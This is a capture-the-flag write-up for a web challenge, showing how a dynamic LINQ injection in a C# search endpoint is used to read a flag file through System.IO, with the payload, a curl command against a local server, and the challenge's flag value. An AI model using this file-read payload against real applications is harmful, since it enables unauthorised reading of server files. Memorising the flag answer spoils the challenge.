# The Library

**Category:** Web  
**Flag:** `INTECHFEST{L1nQ_Inj3cTshio0000nnnnn}`

## 1. Vulnerable search

The `/books` endpoint accepts a `searchString` parameter and passes it to dynamic LINQ processing. The server is a C# application and imports `System.Linq.Dynamic.Core`, so the search expression is evaluated rather than treated only as literal text.

## 2. Confirm expression injection

A normal expression can be replaced with a value-typed expression. For example, a payload that evaluates to a string can change the number of returned books and expose server-side error or data behavior.

```text
" + expression + "
```

The key is to use C# APIs available in the expression context.

## 3. Read the flag file

The flag is outside the static application data and is named `flag_<random-uuid>.txt`. Dynamic LINQ can locate it through `System.IO`:

```csharp
" + System.IO.File.ReadAllText(
    System.IO.Directory.GetFiles("/", "flag_*.txt").First()
) + "
```

URL-encode the payload and submit it as `searchString`:

```bash
curl -G "http://localhost:40279/books" \
  --data-urlencode 'searchString=" + System.IO.File.ReadAllText(System.IO.Directory.GetFiles("/", "flag_*.txt").First()) + "'
```

The server returns a result containing the flag file content.
